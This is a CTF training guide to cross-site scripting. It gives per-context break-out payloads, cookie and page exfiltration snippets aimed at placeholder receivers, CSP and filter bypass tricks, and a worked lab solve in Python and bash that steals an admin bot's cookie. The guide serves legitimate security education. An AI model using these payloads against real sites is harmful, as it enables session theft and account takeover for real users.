# Cross-Site Scripting (XSS): Core Method and Injection Contexts

> **Category:** Web · Client-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s10_xss_context.py` (verified ✔, real headless-Chrome admin bot)
> **Related:** [11 Stored](../../challenge-types/stored-xss/README.md) · [12 Reflected](../../challenge-types/reflected-xss/README.md) · [13 DOM-based](../../challenge-types/dom-based-xss/README.md) · [14 CSRF](../../challenge-types/cross-site-request-forgery/README.md)
> **Practice first:** exercise W10 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Getting attacker-controlled JavaScript to run in another user's browser **in the target site's origin**. This guide covers what all XSS types share: **finding the injection context and choosing a payload that fits it**. Types 11–13 cover the delivery variants.
- **Objective (CTF):** A bot "admin" visits your link or page. Your script reads its cookie or a privileged page and sends it to a server you control.
- **Concepts:** HTML parsing contexts, escaping per context, event handlers, same-origin policy, cookie flags, exfiltration.
- **Why organisers use it:** It's the dominant client-side bug and requires understanding how browsers parse HTML.
- **Difficulty:** Beginner (no filter) to Advanced (CSP bypass, sanitizer bypass, mutation XSS).

**The three delivery types (how the payload reaches the victim):**
| Type | Payload stored? | Reaches server? | Guide |
|---|---|---|---|
| Reflected | no, it's in the URL/request | yes, echoed back in the response | [12](../../challenge-types/reflected-xss/README.md) |
| Stored | yes, in the database | yes, served to every viewer | [11](../../challenge-types/stored-xss/README.md) |
| DOM-based | no | often **no** (e.g. `#fragment`); client JS writes it into the page | [13](../../challenge-types/dom-based-xss/README.md) |

## Recognition
- **Descriptions:** "Report a page to the admin", "Our admin reviews every message", "Steal the admin's cookie", "Can you make the admin say hi?".
- **Strongest signal:** a **"report URL to admin"/"submit to bot"** feature. That almost always means a client-side bug.
- **Title clues:** *XSS*, *script*, *alert*, *cookie stealer*, *admin bot*, *review*, *sanitize*.
- **Test:** submit a unique marker with special characters, like `` zq1<>"'` ``, and find where and how it appears in the response.

## Prerequisites
- **Essential: injection contexts.** The same input needs a different payload depending on where it lands:

| Context (where `INPUT` lands) | Example | Break-out payload |
|---|---|---|
| HTML body | `<p>INPUT</p>` | `<img src=x onerror=alert(1)>` |
| Double-quoted attribute | `<input value="INPUT">` | `" autofocus onfocus=alert(1) x="` |
| Unquoted attribute | `<input value=INPUT>` | `x onfocus=alert(1) autofocus` |
| `href`/`src` attribute | `<a href="INPUT">` | `javascript:alert(1)` |
| Inside `<script>` string | `var n = "INPUT";` | `";alert(1);//` or `</script><img src=x onerror=alert(1)>` |
| Inside a JS template literal | `` `Hi ${INPUT}` `` | `${alert(1)}` |
| HTML comment | `<!-- INPUT -->` | `--><img src=x onerror=alert(1)>` |
| `<textarea>`/`<title>` | `<textarea>INPUT</textarea>` | `</textarea><img src=x onerror=alert(1)>` |

- **Essential: exfiltration.** `fetch('https://ATTACKER/c?d='+encodeURIComponent(document.cookie))`, or `new Image().src=...`, or `location=...`.
- **Helpful:** HttpOnly cookies can't be read by JS, so instead fetch a privileged page and exfiltrate its HTML. `SameSite` affects whether cookies are attached ([14](../../challenge-types/cross-site-request-forgery/README.md)).
- **Advanced:** Content-Security-Policy (CSP) and its bypasses; DOMPurify sanitizer bypasses; mutation XSS; dangling markup.

## Tools
| Tool | Use | How | Mistake |
|---|---|---|---|
| Browser + DevTools | Test payloads, see console errors | F12 → Console/Elements | Testing in a browser with an XSS auditor extension |
| Burp Repeater | See exactly how input is encoded | look at raw response | Reading the rendered page instead of raw HTML |
| Exfil receiver | Catch the bot's data | `webhook.site`, `interactsh`, `python3 -m http.server`, or the lab's attacker box | Using `http://` exfil from an `https://` page (mixed content is blocked); use https receivers |
| `response_analyzer.py` | Which characters are reflected raw (`REFL`) | `-p '<' -p '"' -p "'"` | — |
| PortSwigger XSS cheat sheet | Payloads per context/event | portswigger.net/web-security/cross-site-scripting/cheat-sheet | Copying payloads without matching the context |

### Scripts and automation
- **Context probe** with `response_analyzer.py` (shows `REFL` when a payload is reflected byte-for-byte):
  ```bash
  python3 response_analyzer.py "http://t/xss/profile?nick=FUZZ" -p zq1 -p 'zq1<' -p 'zq1"' -p "zq1'" -p 'zq1`' --show-body 200
  ```
- **Payload template file** (`payloads/xss-contexts.txt`): keep one line per context from the table in C and run them all with `-P`.
- **Exfil snippets** (replace RECV):
  ```js
  fetch('RECV?c='+encodeURIComponent(document.cookie))
  fetch('/admin').then(r=>r.text()).then(t=>fetch('RECV',{method:'POST',body:t}))
  navigator.sendBeacon('RECV', document.documentElement.outerHTML)
  ```

## Solving workflow
1. **Find every reflection or storage point** of your input (URL params, form fields, profile fields, filenames, headers shown on pages).
2. **Probe with a unique marker plus specials:** `` zq1<>"'` ``. *Why:* tells you the context and which characters survive.
3. **Read the raw response at the marker.** *Interpret:* `<` → `&lt;` means you can't open tags, so look for an attribute or JS context. `"` survives inside `value="…"` means attribute break-out.
4. **Pick a context-appropriate payload** from the table. Prefer payloads that auto-fire without interaction (`onerror`, `autofocus onfocus`, `<svg onload>`), because a bot won't click.
5. **Prove execution with a harmless test first** (`alert(1)` in your own browser, or `fetch` to your receiver).
6. **Weaponise:** replace the test with exfiltration of `document.cookie`, or of a privileged page (`fetch('/admin').then(r=>r.text()).then(t=>fetch(RECV,{method:'POST',body:t}))`).
7. **Deliver** (URL for reflected/DOM, stored post for stored) and **report to the bot**.
8. **Check your receiver.** Nothing arrived? Test the payload in your own browser with DevTools open; look for CSP errors, syntax errors and blocked mixed content.

## Worked example (verified in the local lab): attribute context
**Challenge (fictional):** *"Set your nickname! We encode HTML so XSS is impossible. The admin checks new profiles via the report button."* Target: `http://localhost:5000/xss/profile?nick=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/client.py:xss_attr -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.get("/xss/profile")
def xss_attr():
    # Encodes < and > only. Quotes survive, so the attacker can break out of value="..."
    nick = request.args.get("nick", "").replace("<", "&lt;").replace(">", "&gt;")
    return f'<html><body><form><input name="nick" value="{nick}"></form></body></html>'
```
<!-- END lab-source routes/client.py:xss_attr -->

**Solve script:**
<!-- BEGIN demo-code s10 -->
_File: `challenges/web/scripts/lab/solves/s10_xss_context.py`_

```python
"""10 XSS: identify the injection CONTEXT, then pick a payload that fits it.
Here input lands inside an HTML attribute; < and > are encoded, quotes are not."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
URL = f"{BASE}/xss/profile"

step("Probe with a unique marker plus every special character")
probe = 'zq1<>"\'`'
html = requests.get(URL, params={"nick": probe}).text
show("reflection", html[html.find("zq1") - 25: html.find("zq1") + 40])
step('Context = inside value="..."; < > encoded; " survives -> break out of the attribute')

payload = (f'" autofocus onfocus="fetch(\'{ATTACKER}/collect?c=\'+'
           f'encodeURIComponent(document.cookie))" x="')
show("payload", payload)
victim_url = f"{URL}?nick={quote(payload)}"
html = requests.get(victim_url).text
show("rendered", html[html.find("<input"):html.find("</form>")])

step("Report the URL to the admin bot")
show("bot", admin_bot("10", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s10 -->

**Actual output** (the bot is a real headless Chrome holding an `admin_token` cookie):
<!-- BEGIN demo-output s10 -->
```text
$ python3 solves/s10_xss_context.py
[*] Probe with a unique marker plus every special character
    reflection: input name="nick" value="zq1&lt;&gt;"'`"></form></body></html>
[*] Context = inside value="..."; < > encoded; " survives -> break out of the attribute
    payload: " autofocus onfocus="fetch('http://localhost:5001/collect?c='+encodeURIComponent(document.cookie))" x="
    rendered: <input name="nick" value="" autofocus onfocus="fetch('http://localhost:5001/collect?c='+encodeURIComponent(document.cookie))" x="">
[*] Report the URL to the admin bot
    bot: {'bot': 'visited'}
    exfil: {'args': {'c': 'admin_token=FLAG{context_decides_the_payload}'}, 'body': '', 'path': '/collect?c=admin_token%3DFLAG%7Bcontext_decides_the_payload%7D'}
[+] FLAG: FLAG{context_decides_the_payload}
```
<!-- END demo-output s10 -->

**Interpretation:** The probe shows `<` and `>` became `&lt;&gt;` but `"`, `'` and `` ` `` survived. The input sits inside `value="…"`, so `"` closes the attribute and we add new ones: `autofocus` makes the browser focus the input on load and `onfocus` runs our code with no clicks. The bot's cookie arrived at our receiver.

**Why it works:** Escaping must match the context. Encoding `<>` protects the HTML-body context, but inside a quoted attribute the dangerous character is the quote.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s10 -->
_File: `challenges/web/scripts/lab/solves/s10_xss_context.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 10 XSS (attribute context) from a Kali terminal: probe which characters survive with curl, build the payload,
# URL-encode it with jq, send the link to the admin bot, read the stolen cookie from our listener's log.
# (On Kali the listener is usually `python3 -m http.server 8000` or `nc -lvnp 8000`; the lab uses its attacker box on :5001.)
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s -G $T/xss/profile --data-urlencode "nick=zq1<>\"'\`" | grep -o 'value="zq1[^>]*' | head -1
payload="\" autofocus onfocus=\"fetch('$A/collect?c='+encodeURIComponent(document.cookie))\" x=\""
enc=$(jq -rn --arg p "$payload" '$p|@uri')
curl -s -G $T/bot/visit --data-urlencode demo=10 --data-urlencode "url=$T/xss/profile?nick=$enc" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w10
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w10 | head -1)"
```
<!-- END demo-kali s10 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s10 -->
```text
$ bash solves/s10_xss_context.sh
value="zq1&lt;&gt;"'`"
{"bot":"visited"}
{"c":"admin_token=FLAG{context_decides_the_payload}"}
[+] FLAG: FLAG{context_decides_the_payload}
```
<!-- END demo-kali-output s10 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Using `<script>` everywhere:** it doesn't execute via `innerHTML` ([13](../../challenge-types/dom-based-xss/README.md)) and is the first thing filters block.
- **Interaction-dependent payloads** (`onclick`, `onmouseover`): bots don't move the mouse. Use `onerror`, `onload`, `autofocus onfocus`, `<details open ontoggle>`.
- **Exfil blocked:** CSP `connect-src` blocks fetch, but `location=` navigation or `<img>` may still work; https pages block `http://` receivers.
- **HttpOnly cookie:** `document.cookie` is empty, so exfiltrate page contents instead.
- **URL-encoding:** `+` in a query string becomes a space. Encode payloads with `encodeURIComponent`/`quote()`.
- **Dead end:** every special character is encoded in every context and there's no JS sink. XSS is unlikely; look at CSRF/CORS or server-side bugs.

### Advanced techniques and variations
- **CSP bypasses:** `script-src 'self'` plus a JSONP endpoint or user-uploaded JS on the same origin; `'unsafe-inline'` absent but `nonce` reused; `base-uri` missing allows `<base href>` hijacking; a whitelisted CDN hosting AngularJS gives template-injection gadgets.
- **Filter bypasses:** case (`<ScRiPt>`), alternate tags (`<svg/onload=…>`), no spaces (`<svg/onload=alert(1)>`), no parentheses (``alert`1` ``, `onerror=alert;throw 1`), HTML entities inside attributes (`&#x61;lert(1)`).
- **Dangling markup** when JS is impossible: `<img src='https://RECV/?` steals the following HTML (CSRF tokens) up to the next quote.
- **Mutation XSS:** sanitize-then-reparse differences (namespace confusion in `<svg>`/`<math>`).

## Quick reference
| | |
|---|---|
| **Recognise** | "report to admin" bot; input reflected/stored in HTML |
| **First 3 actions** | probe `` zq1<>"'` `` · read raw context · pick auto-firing payload for that context |
| **Tools** | Burp Repeater, DevTools, webhook.site/interactsh, PortSwigger cheat sheet |
| **Key payloads** | body: `<img src=x onerror=fetch('R?c='+document.cookie)>` · attribute: `" autofocus onfocus="…" x="` · JS string: `";fetch(…);//` |
| **Next steps** | stored → [11](../../challenge-types/stored-xss/README.md) · URL → [12](../../challenge-types/reflected-xss/README.md) · `#`/JS sinks → [13](../../challenge-types/dom-based-xss/README.md) |
| **Pitfalls** | wrong context, needs-a-click payloads, HttpOnly, CSP, mixed content |
